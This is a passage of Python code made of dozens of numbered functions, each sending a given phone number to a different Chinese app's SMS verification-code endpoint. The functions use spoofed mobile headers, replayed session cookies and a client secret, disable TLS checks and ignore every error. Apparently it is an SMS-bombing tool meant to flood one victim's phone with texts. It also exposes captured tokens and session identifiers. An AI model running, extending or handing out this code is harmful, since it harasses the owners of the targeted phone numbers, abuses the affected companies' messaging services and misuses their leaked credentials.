    payload = {'clientId': 'bb636806d4c8486da5e759856cf5aa1d', 'accountName': phone, 'clientSecret': 'f48b8985b57746ac8f4cdfc0f2c9a44a', 'language': 'zh-CN'}
    try:
        return requests.post(url, params=params, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_149_pfm_qlbeoka(phone):
    url = 'https://pfm.qlbeoka.com/auth/phoneCode'
    headers = {'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.11.0', 'source': '1', 'versionCode': '29', 'language': '1', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'pfm.qlbeoka.com', 'Connection': 'Keep-Alive'}
    payload = {'phone': phone, 'type': 1}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_150_prodappv2_niujinxiaoying(phone):
    url = 'https://prodappv2.niujinxiaoying.com/api/sms/verification-code'
    headers = {'Accept-Encoding': 'gzip', 'User-Agent': 'Android 14, level 34; ROM Vivo/FuntouchOS; vivo iPA2375; version 3.0.0.0', 'Authorization': 'Bearer', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'prodappv2.niujinxiaoying.com', 'Connection': 'Keep-Alive'}
    payload = {'phoneNumber': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_151_mplay_api_shifoukeji(phone):
    url = 'https://mplay-api.shifoukeji.com/api/sms'
    headers = {'Host': 'mplay-api.shifoukeji.com', 'Connection': 'keep-alive', 'Accept': 'application/json, text/plain, */*', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36', 'Content-Type': 'application/json', 'Origin': 'https://fr-static.fafuruidj.com', 'X-Requested-With': 'com.farui.esports', 'Sec-Fetch-Site': 'cross-site', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://fr-static.fafuruidj.com/', 'Accept-Encoding': 'gzip, deflate', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7'}
    payload = {'phone': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_152_jy_mpsj99(phone):
    url = 'https://jy.mpsj99.com/api/sms/send'
    headers = {'device-id': 'android_0c53c6db35dc0fb4', 'token': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'jy.mpsj99.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'SERVERID=b999b91d448b2f0996831281c28c4a8f|1789088412|1789088410'}
    payload = {'event': 'mobilelogin', 'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_153_master_huishare(phone):
    url = f'https://master.huishare.com/api.php?s=&s=User%2Fverify&version=2&phone={phone}&type=1'
    headers = {'Host': 'master.huishare.com', 'Connection': 'Keep-Alive', 'User-Agent': 'Mozilla/5.0 (Linux; U; Android 14; zh-cn; iPA2375 Build/UP1A.231005.007) AppleWebKit/533.1 (KHTML, like Gecko) Version/4.0 Mobile Safari/533.1', 'Accept-Encoding': 'gzip'}
    try:
        return requests.post(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_154_z8zl2oyv_qiaowenai(phone):
    url = 'https://z8zl2oyv.qiaowenai.com/api/sms/sendCode'
    headers = {'version': '1.9.0', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'z8zl2oyv.qiaowenai.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'scene': 'YZMDL', 'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_155_qijulive(phone):
    url = f'https://api.qijulive.com/api/client/base/send_sms_code?mobile={phone}'
    headers = {'user-agent': 'Dart/2.19 (dart:io)', 'accept-encoding': 'gzip', 'host': 'api.qijulive.com'}
    try:
        return requests.get(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_156_a_shop_astar(phone):
    url = 'https://a.shop-astar.com/wapapi/login/getVerificationCode'
    headers = {'Version': '1.0.0', 'Accept': '*/*', 'Access-Control-Allow-Headers': 'X-Requested-With', 'Access-Control-Allow-Origin': '*', 'apptype': 'android', 'appversion': '33', 'appversionname': '1.6.6', 'Cache-Control': 'max-age=60', 'Connection': 'keep-alive', 'Cookie': 'PHPSESSID=5a51ee502810d07e93311e0f358bfa16', 'sign': '50dd1594e1eacf0a8c325dbfe0502c64', 'user-cookie': 'PHPSESSID=5a51ee502810d07e93311e0f358bfa16', 'Vary': 'Accept-Encoding', 'X-Requested-With': 'XMLHttpRequest', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'a.shop-astar.com', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.10.0'}
    payload = {'mobile': phone, 'type': 'register'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_157_gaolihe(phone):
    url = 'https://www.gaolihe.com/prod-api/auth/sendSms'
    headers = {'Authorization': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'www.gaolihe.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'username': phone, 'type': 'register'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_158_data_mijiaoyu(phone):
    url = f'https://data.mijiaoyu.cn/service/sms/send?mobile={phone}&type=2'
    headers = {'user-agent': 'Dart/3.4 (dart:io)', 'accept-encoding': 'gzip', 'cookie': 'acw_tc=6a0f8be917886738761925560e4cbcf8e79afc57fa703701978c0899e3329c', 'entrance': 'rlos-app', 'host': 'data.mijiaoyu.cn', 'content-type': 'application/json;charset=utf-8', 'token': ''}
    try:
        return requests.get(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_159_fengmiantech(phone):
    url = 'https://api.fengmiantech.cn/app/auth/code/send'
    headers = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'api.fengmiantech.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    data = {'mobile': phone}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_160_xj_kingsmith(phone):
    url = 'https://xj.kingsmith.com.cn/V0.1/index.php'
    headers = {'user-agent': 'Dart/3.11 (dart:io)', 'imei': 'UP1A.231005.007', 'timezoneoffset': '8', 'accept-encoding': 'gzip', 'channel': 'KSFit', 'buildnumber': '5263', 'content-type': 'application/json', 'timezoneoffsetminute': '480', 'country': 'CN', 'language': 'zh_CN', 'appver': '6.2.1', 'host': 'xj.kingsmith.com.cn', 'timezonename': 'CST'}
    payload = {'service': 'sms.get', 'phone': phone, 'handle': '1'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_161_api_app_jixiangedus(phone):
    url = 'https://api-app.jixiangedus.com/userApi/app/user/sendVerificationCode'
    headers = {'applicationId': 'com.shufan.guanshuwh', 'appInfo': 'appName=%E8%A7%82%E4%B9%A6%E6%96%87%E5%8C%96&bundleId=com.shufan.guanshuwh&versionName=1.0.0&versionCode=1&osType=Android&uid=11494&device=iPA2375&osVersion=14', 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'api-app.jixiangedus.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.11.0'}
    payload = {'mobile': phone, 'nationCode': '86'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_162_jd_gongfudou(phone):
    url = 'https://jd.gongfudou.com/api/v1/mobile_codes'
    headers = {'login-key': 'send-code-value', 'app_type': '0', 'HagentiVersion': '58', 'AppVersion': '58', 'Platform': 'hagenti_android', 'Authorization': 'Token token=', 'GfdUserAgent': 'printer:null-null service_sn:null app_version:3.4.2 brand:vivo model:iPA2375 os:Android os_version:14', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'jd.gongfudou.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    data = {'mobile': phone}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_163_api_bus_lsym(phone):
    url = 'https://api-bus.lsym.cn/sam/phone/send/code'
    headers = {'user-agent': 'Dart/3.8 (dart:io)', 'systemtimestamp': '1788700428', 'businessside': '2', 'version': '1.0.0', 'accept-encoding': 'gzip', 'channel': '22', 'systemsign': 'c695aa0dd346dff29f51dde1d87ae236a4496967', 'host': 'api-bus.lsym.cn', 'x-trace-id': 'eee7299d-5cb4-49a6-a905-413e984ff6f1', 'content-type': 'application/json', 'x-app-version': '1.6.4'}
    payload = {'phone': phone, 'codeEnum': 1}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_164_taichi_chint(phone):
    url = f'https://taichi.chint.com:6443/eam/api-sms-code/sendSms?phone={phone}'
    headers = {'Host': 'taichi.chint.com:6443', 'Connection': 'keep-alive', 'Accept': 'application/json, text/plain, */*', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36', 'Origin': 'https://taichi.chint.com:6443', 'X-Requested-With': 'cn.appliedata.photovoltaicstar', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://taichi.chint.com:6443/', 'Accept-Encoding': 'gzip, deflate', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7', 'Cookie': 'SECKEY_ABVK=VVSGKLmvLcbiovveJ9cBEVEaTbFWE4Nt06tMnXj4A44%3D; BMAP_SECKEY=5XniJm9NKVcE3AlPchVQ_4WHdwRLs-0Zs-k30OL4AgTYX_dQqBJtKSN7KsXTAqOWygHSCbPIRRoJOkwF-dWfayIQoN8uGaMhn4bkpTVvgIW1A91B59b7RnoehkMX5wVOQnLQdgXTyo63rN8ZuaLssC0cKtf7kyYOjGP2q1cX9i3ObTGrFN0ND88UuBicZpwQ; SESSION=d562e9c7-8383-4aae-b78c-c7884d1d14e4'}
    try:
        return requests.post(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_165_release_bshss(phone):
    url = f'https://release.bshss.com/api/member/auth/phone/code?phone={phone}'
    headers = {'token': '', 'Host': 'release.bshss.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.12.0'}
    try:
        return requests.get(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_166_shldw(phone):
    url = 'https://shldw.com/dev-api/register/code'
    headers = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'shldw.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'phonenumber': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_167_hms_ydapi_huapudao(phone):
    url = 'https://hms-ydapi.huapudao.com/yidao/mapp/global/verification_code/send_verification_code'
    headers = {'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'hms-ydapi.huapudao.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.0'}
    data = {'platform': '1', 'platform_system_version': '14', 'machine_type': 'vivo iPA2375', 'app_version': '0.1.9', 'api_version': '1', 'net_type': '', 'phone': phone, 'send_type': '3'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_168_wandao_info(phone):
    url = f'https://api.wandao.info/api/v1/front/auth/sms/{phone}?defaultRegion='
    headers = {'appVersion': '1.0.0', 'x-client-version': '1.0.0', 'osVersion': 'Android 14', 'channel': '1', 'client-type': '2', 'model': 'iPA2375', 'packageName': 'com.wandao.app', 'deviceId': '65B1772550C2E4F2881566E97F5C2FE5', 'appChannel': 'MI', 'platform': 'android', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Host': 'api.wandao.info', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'acw_tc=7030902817890261525895223e2d716015d0b0f44234bd52f3aebbf1c2; cdn_sec_tc=7030902817890261525895223e2d716015d0b0f44234bd52f3aebbf1c2'}
    try:
        return requests.get(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_169_wx_cnctzjx(phone):
    url = 'http://wx.cnctzjx.cn:8089/prod-api/phone/verifyCode/send'
    headers = {'Authorization': 'Bearer', 'Accept-Language': 'zh-CN', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'wx.cnctzjx.cn:8089', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'account': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_170_eyasapi_job5156(phone):
    url = 'https://eyasapi.job5156.com/verify/dynamic/login'
    headers = {'Cookie': 'area=14010000;appType=app;appVersion=android-11.32.0;uuid=97995388-a405-4c0e-9edc-f7ab1251674e;os=android-14;hardware=iPA2375;accountFrom=5010017;sensors_distinct_id=4c5cd0f9e2100d36;oaid=97593b844370ce7adf3985123c81b89c122629a7e443ff70700866f66279391d;', 'appType': 'app', 'posTypeNewFlag': 'true', 'version': '2.0', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36', 'Host': 'eyasapi.job5156.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    params = {'mobile': phone, 'isCheckAccount': 'false'}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_171_shecarefertility(phone):
    url = 'https://api.shecarefertility.com/ThermometerV2/veri/getCodeV3'
    headers = {'Accept': 'application/json', 'User-Agent': 'shecare/7.4.4 (iPA2375; Android 14)', 'Device-Token': 'ffffffff-e8c7-d537-ffff-ffffef05ac4a', 'authToken': '', 'Content-Type': 'application/json', 'Host': 'api.shecarefertility.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'phoneNumber': phone, 'type': 1}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_172_43_143(phone):
    url = 'http://43.143.148.105:31061/api/auth/sendCode'
    headers = {'X-Device-Id': 'd_mu20qyxp_yb10c0co', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': '43.143.148.105:31061', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'phone': phone, 'scene': 'register'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_173_dg_huajiaxianhua(phone):
    url = 'https://dg.huajiaxianhua.com/addons/shopro/sms/send'
    headers = {'platform': 'App', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'dg.huajiaxianhua.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'mobile': phone, 'event': 'register'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_174_ddks_top(phone):
    url = 'https://ddks.top/api/sms/sendCode'
    headers = {'token': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'ddks.top', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    data = {'mobile': phone, 'scene': 'ZC'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_175_cgzd_hejihua(phone):
    url = 'https://cgzd.hejihua.com/api/sso/sso/sendVerificationCode/v1'
    headers = {'Host': 'cgzd.hejihua.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.14.9', 'X-APP-SOURCE': 'app'}
    params = {'phoneNum': phone}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_176_183_62(phone):
    url = 'http://183.62.135.193:806/api/cynouser/send'
    headers = {'user-agent': 'Dart/3.8 (dart:io)', 'content-type': 'application/json; charset=UTF-8', 'accept-encoding': 'gzip', 'host': '183.62.135.193:806'}
    payload = {'phone': phone, 'scene': 'register'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_177_saxdashi(phone):
    url = 'https://api.saxdashi.com/User/sendWxMsg'
    headers = {'accept': 'application/json, text/plain, */*', 'Host': 'api.saxdashi.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'PHPSESSID=8209a2b7100b1ad5fc9a21f81d195131', 'User-Agent': 'okhttp/4.12.0'}
    files = {'sign': (None, ''), '_t': (None, '1789633404'), 'plat': (None, 'android'), 'uid': (None, '0'), 'user_id': (None, '0'), 'version': (None, '9.0.0'), 'phone': (None, phone)}
    try:
        return requests.post(url, files=files, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_178_xinxiniupi(phone):
    url = 'http://app.xinxiniupi.com:9003/xiniupi-boot/wx/user/sendCode'
    headers = {'user-agent': 'Dart/3.11 (dart:io)', 'accept-encoding': 'gzip', 'host': 'app.xinxiniupi.com:9003', 'app-language': 'chinese', 'content-type': 'application/json', 'app-token': ''}
    params = {'internationalCode': '+86', 'phone': phone}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_179_center_bd36524(phone):
    url = f'https://center.bd36524.com/api/admin/mobile/registerCode/{phone}'
    headers = {'Host': 'center.bd36524.com', 'Connection': 'keep-alive', 'Authorization': 'Bearer', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Accept': '*/*', 'X-Requested-With': 'uni.UNI63B515B', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://center.bd36524.com/app/?t=10.10.363&app=1', 'Accept-Encoding': 'gzip, deflate', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7'}
    try:
        return requests.get(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_180_chunnian(phone):
    url = 'https://app.chunnian.com/v1/console/upms/user/get_verification_code'
    headers = {'BaseUrlName': 'WEB_SERVICE_URL', 'Connection': 'keep-alive', 'accept-language': 'zh-CN', 'Accept': '*/*', 'Authorization': 'Bearer', 'X-AccessToken': '', 'X-RefreshToken': '', 'X-ClientId': 'APP', 'X-VSE-Token': '', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'app.chunnian.com', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.0'}
    payload = {'clientType': 'APP', 'receiver': phone, 'sendBy': 'PHONE', 'type': 'LOGIN'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_181_taasstore_dbn(phone):
    url = 'https://taasstore.dbn.cn/api/buyer/basic/member/login/sendLoginSms'
    headers = {'systemId': '31', 'Cache-Control': 'no-cache', 'Accept': 'application/json, text/plain, */*', 'Referer': 'https://taasstore.dbn.cn', 'source': 'talent', 'signToken': '3336B7C506C31634', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'taasstore.dbn.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'JSESSIONID=3749DF8945E048647C5861B7475043C6'}
    payload = {'loginName': phone, 'systemId': '31'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_182_fanji_nxm(phone):
    url = f'https://fanji.nxm.fjctrlwdt.com/prod-api/sms/send?phone={phone}&prefix=86'
    headers = {'did': '205cb97dbcc2e3855b350d57b116eec29', 'language': 'zh-CN', 'Host': 'fanji.nxm.fjctrlwdt.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/5.0.0-alpha.2'}
    try:
        return requests.get(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_183_astrocyte_tech(phone):
    url = 'http://app.astrocyte-tech.com:81/verify'
    headers = {'X-AUTH-TOKEN': '', 'clientVersion': '4.5.2', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/x-www-form-urlencoded;charset=utf-8', 'Host': 'app.astrocyte-tech.com:81', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    data = {'mobile': phone, 'send_type': '1', 'verify_type': '4'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_184_ykt_kelas(phone):
    url = 'https://ykt.kelas.cn/driver-api/login/send-sms'
    headers = {'Authorization': 'Bearer', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'ykt.kelas.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'phone_number': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_185_sc959(phone):
    url = f'http://app.sc959.cn/rest/user/verify/code?mobile={phone}'
    headers = {'Content-Type': 'application/json;charset=UTF-8', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Host': 'app.sc959.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        return requests.get(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_186_as_sdwyjob(phone):
    url = 'https://as.sdwyjob.com/api/v1/auth/sms'
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'Accept': 'application/json, text/plain, */*', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Authorization': 'Bearer undefined', 'sec-ch-ua-platform': '"Android"', 'sec-ch-ua': '"Not)A;Brand";v="8", "Chromium";v="138", "Android WebView";v="138"', 'sec-ch-ua-mobile': '?1', 'appType': 'wyjob', 'x-appVersion': '1.0.1', 'x-os': 'Android', 'Origin': 'http://localhost', 'X-Requested-With': 'com.sudaotech.awyjz', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'http://localhost/', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7'}
    data = {'mobile': phone, 'reviewer': 'false'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_187_zevwozdp9i_execute_api(phone):
    url = 'https://zevwozdp9i.execute-api.cn-north-1.amazonaws.com.cn/prod/oauth/'
    headers = {'User-Agent': 'okhttp/4.9.3', 'Accept-Encoding': 'gzip', 'token': 'null', 'region': 'null', 'systemid': 'android_d8dfc57ecbf8dc3c', 'content-type': 'application/json; charset=UTF-8'}
    payload = {'header': {'account': phone, 'app_name': 'SilverStar', 'app_version': '1.2.6.2405101731', 'calling_code': '0086', 'client_id': 'yugong_app', 'language': 'zh', 'terminal': 'OnePlus_PJE110_PJE110'}, 'payload': {'intent': 'register', 'opt': 'get_verify_code'}}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_188_rider_tengyueda(phone):
    import time
    url = 'https://rider.tengyueda.net/rider/login/sms'
    headers = {'User-Agent': 'Dart/3.3 (dart:io)', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json', 'app_brand': 'OnePlus', 'app_longitude': '0.0', 'app_model': 'PJE110', 'app_time': str(int(time.time())), 'app_release': '16', 'app_code': '92', 'app_latitude': '0.0', 'app_uuid': 'TP1A.220905.001', 'app_token': '', 'app_system': '1'}
    payload = {'phone': phone, 'pub_device_system': 1, 'pub_device_model': 'PJE110', 'pub_device_release': '16', 'pub_device_brand': 'OnePlus', 'pub_device_uuid': 'TP1A.220905.001', 'pub_app_code': 92, 'pub_area_geo': 0, 'pub_area_name': '', 'pub_city_geo': 0, 'pub_city_name': '', 'pub_longitude': 0.0, 'pub_latitude': 0.0, 'pub_token': '', 'pub_type': 0, 'type': 0}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_189_bsitefront_nanyangfangchan(phone):
    url = f'https://bsitefront.nanyangfangchanwang.com/v1/website/user/login/verificationCode/{phone}'
    headers = {'User-Agent': 'okhttp/4.11.0', 'Accept-Encoding': 'gzip', 'cityid': '7', 'miniappcode': '1', 'terminal': 'app-android', 'cid': 'be3dcdb4-1f08-3d60-b388-775091ff04e9', 'equipment': 'eyJicmFuZCI6Ik9uZVBsdXMiLCJkZXZpY2VfaWQiOiJiZTNkY2RiNC0xZjA4LTNkNjAtYjM4OC03NzUwOTFmZjA0ZTkiLCJtb2RlbCI6IlBKRTExMCIsInN5c3RlbSI6ImFuZHJvaWQiLCJzeXN0ZW1fdmVyc2lvbiI6IjE2In0=', 'agentid': '0', 'app_version': '3.6.50'}
    try:
        return requests.get(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_190_qsmoto(phone):
    url = 'https://api.qsmoto.com/sys/app/auth/sms-code'
    headers = {'MN-OsVersion': '14', 'MN-Source': 'App', 'MN-DeviceModel': 'iPA2375', 'MN-OsName': 'android', 'MN-Device': 'vivo', 'MN-Version': '2.0.0', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'api.qsmoto.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'phone': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_191_admin_lanchengservice(phone):
    url = 'https://admin.lanchengservice.com/xhy-user-gateway/user/sendMsg'
